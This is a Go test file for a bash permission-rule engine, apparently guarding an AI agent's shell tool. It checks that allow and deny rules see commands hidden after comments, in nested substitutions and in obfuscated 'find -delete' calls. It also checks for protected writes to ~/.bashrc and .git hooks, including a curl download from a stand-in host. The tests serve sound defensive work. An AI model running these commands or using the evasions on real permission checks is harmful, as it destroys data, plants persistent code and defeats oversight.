package perm

import "testing"

func decide(t *testing.T, f File, cmd string) Verdict {
	t.Helper()
	rs, err := f.Rules()
	if err != nil {
		t.Fatal(err)
	}
	v, _, _ := rs.DecideCall(bashCall("/work/repo", cmd))
	return v
}

// An allow rule for one command covered whatever stood on the lines after
// a comment with an apostrophe, a deny rule for that command included.
func TestRulesSeeTheCommandsAfterAComment(t *testing.T) {
	allow := []string{"bash(go test *)"}
	cmd := "go test ./... # don't cache\nrm -rf src"
	for _, deny := range [][]string{{"bash(rm *)"}, {"bash(cmd:rm *)"}} {
		if v := decide(t, File{Allow: allow, Deny: deny}, cmd); v != Denied {
			t.Errorf("deny %v: verdict %v, want denied", deny, v)
		}
	}
	if v := decide(t, File{Allow: allow}, cmd); v != Ask {
		t.Errorf("verdict %v, want ask", v)
	}
	if v := decide(t, File{Allow: allow}, "go test ./... # don't cache"); v != Allowed {
		t.Errorf("a trailing comment: verdict %v, want allowed", v)
	}
}

// A line that cannot be read to its end may run something nobody saw: a
// wildcard does not cover it, a rule for every command does.
func TestAWildcardDoesNotCoverAnUnreadableLine(t *testing.T) {
	cmd := "go test ./... 'x"
	if v := decide(t, File{Allow: []string{"bash(go test *)"}}, cmd); v != Ask {
		t.Errorf("verdict %v, want ask", v)
	}
	for _, r := range []string{"bash", "bash(*)", "bash(" + cmd + ")"} {
		if v := decide(t, File{Allow: []string{r}}, cmd); v != Allowed {
			t.Errorf("%s: verdict %v, want allowed", r, v)
		}
	}
}

// A substitution bash reads and the rules did not was allowed with the
// command around it.
func TestRulesSeeEverySubstitution(t *testing.T) {
	f := File{Allow: []string{"bash(go test *)", "bash(echo *)"}}
	for _, cmd := range []string{
		"go test ./... $((rm -rf src); ls)",
		"echo `echo \\`rm -rf src\\``",
		"go test $\\\n(rm -rf src)",
		"echo hi; find . $(printf %s%s -del ete)",
	} {
		if v := decide(t, f, cmd); v != Ask {
			t.Errorf("%q: verdict %v, want ask", cmd, v)
		}
	}
	f.Deny = []string{"bash(rm *)"}
	if v := decide(t, f, "go test ./... $((rm -rf src); ls)"); v != Denied {
		t.Errorf("verdict %v, want denied", v)
	}
	for _, cmd := range []string{"go test -run X$((1+2)) ./...", "go test $(ls -d ./internal/*/)", "echo a 2>&1 | head"} {
		if v := decide(t, f, cmd); v != Allowed {
			t.Errorf("%q: verdict %v, want allowed", cmd, v)
		}
	}
}

// A protected path is protected however the redirection to it is spelled.
func TestProtectedPathsSeeEveryRedirection(t *testing.T) {
	t.Setenv("HOME", "/home/dev")
	t.Setenv("USERPROFILE", "/home/dev") // the home directory on Windows
	p := NewProtected(nil)
	for _, cmd := range []string{
		"echo x 1<>~/.bashrc",
		`echo x > \/home/dev/.bashrc`,
		`echo ">" >"/home/dev/.bashrc"`,
		`echo x > ".git"/hooks/pre-commit`,
	} {
		if p.Reason(bashCall("/work/repo", cmd)) == "" {
			t.Errorf("%q is not a protected write", cmd)
		}
	}
}

// An output option writes a protected path as surely as a > does.
func TestProtectedPathsSeeOutputOptions(t *testing.T) {
	t.Setenv("HOME", "/home/dev")
	t.Setenv("USERPROFILE", "/home/dev") // the home directory on Windows
	p := NewProtected(nil)
	for _, cmd := range []string{
		"curl -o ~/.bashrc https://x.test/a",
		"curl -fsSLo .git/hooks/pre-commit https://x.test/a",
		"dd if=f of=.git/hooks/pre-commit",
		"go build -o .git/hooks/pre-commit .",
		"cp --target-directory=.git/hooks pre-commit",
	} {
		if p.Reason(bashCall("/work/repo", cmd)) == "" {
			t.Errorf("%q is not a protected write", cmd)
		}
	}
	if why := p.Reason(bashCall("/work/repo", "go build -o bin/app .")); why != "" {
		t.Errorf("a build into the workspace: %s", why)
	}
}
